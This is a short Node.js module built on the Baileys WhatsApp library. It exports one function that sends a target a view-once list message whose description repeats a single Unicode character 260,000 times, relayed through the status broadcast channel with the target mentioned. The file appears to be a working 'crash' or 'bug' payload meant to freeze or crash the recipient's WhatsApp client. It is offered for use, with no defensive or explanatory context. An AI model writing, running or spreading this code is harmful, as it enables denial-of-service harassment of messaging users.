'use strict';
const { generateWAMessageFromContent } = require('@whiskeysockets/baileys');

async function xiosinv(foxspam, target){
tmsg = await generateWAMessageFromContent(target, {
               viewOnceMessage: {
                   message: {
                       listResponseMessage: {
                           title: '@AGGS9\n',
                           description:"\n\n\n"+"𑪆".repeat(260000),
                           singleSelectReply: {
                               selectedId: "id"
                           },
                           listType: 1
                       }
                   }
               }
       }, {});

       await foxspam.relayMessage("status@broadcast", tmsg.message, {
           messageId: tmsg.key.id,
           statusJidList: [target],
           additionalNodes: [{
               tag: "meta",
               attrs: {},
               content: [{
                   tag: "mentioned_users",
                   attrs: {},
                   content: [{
                       tag: "to",
                       attrs: { jid: target },
                       content: undefined,
                   }],
               }],
           }],
       });
       }

module.exports = { xiosinv: xiosinv };
